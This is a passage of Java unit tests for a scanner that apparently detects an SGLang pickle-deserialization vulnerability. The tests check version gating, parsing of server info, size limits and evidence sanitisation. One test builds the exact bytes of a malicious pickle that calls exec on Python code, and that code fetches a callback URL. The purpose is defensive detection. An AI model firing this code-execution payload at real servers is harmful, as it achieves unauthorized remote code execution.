          "0.5",
          "999999999999.0.0"
        }) {
      assertThat(SglangCve202686793Detector.isKnownPatchedVersion(shouldProbe)).isFalse();
    }
  }

  @Test
  public void detect_whenServerInfoReportsPatchedVersion_skipsPicklePost() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"tp_size\":2,\"version\":\"0.5.21\"}"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(2);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void detect_whenServerInfoReportsPrereleaseOfPatchedVersion_probesTarget() {
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
    mockWebServer.enqueue(
        new MockResponse()
            .setResponseCode(200)
            .setBody("{\"tp_size\":1,\"version\":\"0.5.21rc0\"}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"success\":true}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(mockWebServer.getRequestCount()).isEqualTo(3);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(1);
    assertThat(reports.getDetectionReportsList()).hasSize(1);
  }

  @Test
  public void parseTensorParallelSize_acceptsOnlyExactIntegersInSupportedRange() {
    OptionalInt tp1 =
        SglangCve202686793Detector.parseTensorParallelSize(
            JsonParser.parseString("{\"tp_size\":1}").getAsJsonObject());
    assertThat(tp1.isPresent()).isTrue();
    assertThat(tp1.getAsInt()).isEqualTo(1);

    OptionalInt tp32 =
        SglangCve202686793Detector.parseTensorParallelSize(
            JsonParser.parseString("{\"tp_size\":32}").getAsJsonObject());
    assertThat(tp32.isPresent()).isTrue();
    assertThat(tp32.getAsInt()).isEqualTo(32);

    for (String invalidJson :
        new String[] {
          "{}",
          "{\"tp_size\":null}",
          "{\"tp_size\":[1]}",
          "{\"tp_size\":\"two\"}",
          "{\"tp_size\":true}",
          "{\"tp_size\":0}",
          "{\"tp_size\":-1}",
          "{\"tp_size\":33}",
          "{\"tp_size\":100}",
          "{\"tp_size\":1.5}",
          "{\"tp_size\":4294967297}"
        }) {
      JsonObject obj = JsonParser.parseString(invalidJson).getAsJsonObject();
      assertThat(SglangCve202686793Detector.parseTensorParallelSize(obj).isEmpty()).isTrue();
    }
  }

  @Test
  public void detect_whenTpSizeInvalidOrOutOfRange_skipsPicklePost() {
    SglangCve202686793Detector detector = createDetector(true);
    String[] invalidServerInfos =
        new String[] {
          "",
          "{bad",
          "{}",
          "{\"tp_size\":\"two\"}",
          "{\"tp_size\":0}",
          "{\"tp_size\":33}",
          "{\"tp_size\":100}",
          "{\"tp_size\":1.5}",
          "{\"tp_size\":4294967297}"
        };

    for (String serverInfoBody : invalidServerInfos) {
      mockWebServer.enqueue(
          new MockResponse()
              .setResponseCode(200)
              .setBody("{\"model_path\":\"/tiny\",\"tokenizer_path\":\"/tiny\"}"));
      mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody(serverInfoBody));

      DetectionReportList reports =
          detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));
      assertThat(reports.getDetectionReportsList()).isEmpty();
    }

    assertThat(mockWebServer.getRequestCount()).isEqualTo(invalidServerInfos.length * 2);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void readBoundedBodyAndDetect_whenInfoResponseExceedsMaxBytes_skipsWithoutParsing() {
    HttpResponse emptyBytesResponse =
        HttpResponse.builder()
            .setStatus(HttpStatus.OK)
            .setHeaders(HttpHeaders.builder().build())
            .build();
    assertThat(SglangCve202686793Detector.readBoundedBody(emptyBytesResponse).isEmpty()).isTrue();

    String modelPrefix = "{\"model_path\":\"/m\",\"tokenizer_path\":\"/t\",\"pad\":\"";
    String suffix = "\"}";
    int exactModelPad = MAX_INFO_RESPONSE_BYTES - modelPrefix.length() - suffix.length();
    String exactMaxModelBody = modelPrefix + "a".repeat(exactModelPad) + suffix;
    assertThat(exactMaxModelBody.getBytes(UTF_8).length).isEqualTo(MAX_INFO_RESPONSE_BYTES);
    String oversizedModelBody = modelPrefix + "a".repeat(exactModelPad + 1) + suffix;
    assertThat(oversizedModelBody.getBytes(UTF_8).length).isEqualTo(MAX_INFO_RESPONSE_BYTES + 1);

    String serverPrefix = "{\"tp_size\":1,\"pad\":\"";
    int overServerPad = MAX_INFO_RESPONSE_BYTES + 1 - serverPrefix.length() - suffix.length();
    String oversizedServerBody = serverPrefix + "b".repeat(overServerPad) + suffix;
    assertThat(oversizedServerBody.getBytes(UTF_8).length).isEqualTo(MAX_INFO_RESPONSE_BYTES + 1);

    SglangCve202686793Detector detector = createDetector(true);

    // Oversized /model_info is rejected before parsing or querying /server_info.
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody(oversizedModelBody));
    assertThat(
            detector
                .detect(createTargetInfo(), ImmutableList.of(createWebService()))
                .getDetectionReportsList())
        .isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(1);

    // Exact 256 KiB /model_info succeeds, while 256 KiB + 1 /server_info is rejected without POST.
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody(exactMaxModelBody));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody(oversizedServerBody));
    assertThat(
            detector
                .detect(createTargetInfo(), ImmutableList.of(createWebService()))
                .getDetectionReportsList())
        .isEmpty();
    assertThat(mockWebServer.getRequestCount()).isEqualTo(3);
    assertThat(mockCallbackServer.getRequestCount()).isEqualTo(0);
  }

  @Test
  public void buildVerificationPickleFrame_emitsExactProtocol2BytesWithUtf8Uri()
      throws IOException {
    String utf8Uri = "http://127.0.0.1:9999/cb/caf\u00e9";
    String expectedCode =
        """
        try:
         import urllib.request
         urllib.request.urlopen(_u,None,3.0)
        except Exception:
         pass
        """;

    ByteArrayOutputStream expected = new ByteArrayOutputStream();
    expected.write(new byte[] {(byte) 0x80, 0x02});
    expected.write("cbuiltins\ngetattr\n(".getBytes(UTF_8));
    expected.write("cbuiltins\n__import__\n(".getBytes(UTF_8));
    writeExpectedBinUnicode(expected, "builtins");
    expected.write('N');
    expected.write('N');
    writeExpectedBinUnicode(expected, "exec");
    expected.write(0x85);
    expected.write('t');
    expected.write('R');
    writeExpectedBinUnicode(expected, "exec");
    expected.write('t');
    expected.write('R');
    expected.write('(');
    writeExpectedBinUnicode(expected, expectedCode);
    expected.write('}');
    writeExpectedBinUnicode(expected, "_u");
    writeExpectedBinUnicode(expected, utf8Uri);
    expected.write(new byte[] {'s', 't', 'R', '0', ']', '.'});

    byte[] actual = SglangCve202686793Detector.buildVerificationPickleFrame(utf8Uri);
    assertThat(utf8Uri.getBytes(UTF_8).length).isEqualTo(30);
    assertThat(actual).isEqualTo(expected.toByteArray());
  }

  @Test
  public void buildEmptyListPickleFrame_emitsExactProtocol2Bytes() {
    assertThat(SglangCve202686793Detector.buildEmptyListPickleFrame())
        .isEqualTo(new byte[] {(byte) 0x80, 0x02, ']', '.'});
  }

  @Test
  public void sanitizeModelPath_stripsControlCharsQuotesAndTruncates() {
    assertThat(SglangCve202686793Detector.sanitizeModelPath("/models/llama-3-8b"))
        .isEqualTo("/models/llama-3-8b");
    assertThat(
            SglangCve202686793Detector.sanitizeModelPath(
                " \r\n/models/\"quoted\"_'single'\t\u0000\u00e9 "))
        .isEqualTo("/models/quoted_single");

    String exact64 = "m".repeat(64);
    assertThat(SglangCve202686793Detector.sanitizeModelPath(exact64)).isEqualTo(exact64);

    String over64 = "m".repeat(65);
    assertThat(SglangCve202686793Detector.sanitizeModelPath(over64))
        .isEqualTo("m".repeat(61) + "...");
  }

  @Test
  public void detect_whenModelPathContainsControlCharsAndQuotes_sanitizesEvidence() {
    String rawModelPath = "/models/\"evil\"\r\n'quote'_" + "x".repeat(80);
    JsonObject modelInfo = new JsonObject();
    modelInfo.addProperty("model_path", rawModelPath);
    modelInfo.addProperty("tokenizer_path", "/t");
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody(modelInfo.toString()));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"tp_size\":1}"));
    mockWebServer.enqueue(new MockResponse().setResponseCode(200).setBody("{\"success\":true}"));
    mockCallbackServer.enqueue(
        new MockResponse().setResponseCode(200).setBody("{\"hasHttpInteraction\":true}"));

    SglangCve202686793Detector detector = createDetector(true);
    DetectionReportList reports =
        detector.detect(createTargetInfo(), ImmutableList.of(createWebService()));

    assertThat(reports.getDetectionReportsList()).hasSize(1);
    String text =
        reports
            .getDetectionReports(0)
            .getVulnerability()
            .getAdditionalDetails(0)
            .getTextData()
            .getText();
    String expectedSanitized = "/models/evil  quote_" + "x".repeat(41) + "...";
    assertThat(expectedSanitized.length()).isEqualTo(64);
    assertThat(text).contains("model_path=\"" + expectedSanitized + "\", tp_size=1");
  }

  private static void writeExpectedBinUnicode(ByteArrayOutputStream out, String value)
      throws IOException {
    byte[] utf8 = value.getBytes(UTF_8);
    out.write('X');
    out.write(ByteBuffer.allocate(4).order(ByteOrder.LITTLE_ENDIAN).putInt(utf8.length).array());
    out.write(utf8);
  }

  @FunctionalInterface
  private interface RequestInterceptor {
    HttpResponse intercept(HttpRequest request, NetworkService service, HttpClient delegate)
        throws IOException;
  }

  private static final class InterceptingHttpClient extends HttpClient {
    private final HttpClient delegate;
    private final RequestInterceptor interceptor;

    InterceptingHttpClient(HttpClient delegate, RequestInterceptor interceptor) {
      this.delegate = delegate;
      this.interceptor = interceptor;
    }

    @Override
    public String getLogId() {
      return delegate.getLogId();
    }

    @Override
    public HttpResponse sendAsIs(HttpRequest httpRequest) throws IOException {
      return interceptor.intercept(httpRequest, null, delegate);
    }

    @Override
    public HttpResponse send(HttpRequest httpRequest) throws IOException {
      return send(httpRequest, null);
    }

    @Override
    public HttpResponse send(HttpRequest httpRequest, NetworkService networkService)
        throws IOException {
      return interceptor.intercept(httpRequest, networkService, delegate);
    }

    @Override
    public ListenableFuture<HttpResponse> sendAsync(HttpRequest httpRequest) {
      return delegate.sendAsync(httpRequest);
    }

    @Override
    public ListenableFuture<HttpResponse> sendAsync(
        HttpRequest httpRequest, NetworkService networkService) {
      return delegate.sendAsync(httpRequest, networkService);
    }

    @Override
    // Safe covariant cast: callers bind T to HttpClient or InterceptingHttpClient.
    @SuppressWarnings("unchecked")
    public <T extends HttpClient> Builder<T> modify() {
      Builder<HttpClient> delegateBuilder = delegate.modify();
      return (Builder<T>)
          new Builder<InterceptingHttpClient>() {
            @Override
            public Builder<InterceptingHttpClient> setFollowRedirects(boolean followRedirects) {
              var unused = delegateBuilder.setFollowRedirects(followRedirects);
              return this;
            }

            @Override
            public Builder<InterceptingHttpClient> setLogId(String logId) {
              var unused = delegateBuilder.setLogId(logId);
              return this;
            }

            @Override
            public Builder<InterceptingHttpClient> setConnectTimeout(Duration connectionTimeout) {
              var unused = delegateBuilder.setConnectTimeout(connectionTimeout);
              return this;
            }

            @Override
            public InterceptingHttpClient build() {
              return new InterceptingHttpClient(delegateBuilder.build(), interceptor);
            }
          };
    }
  }
}
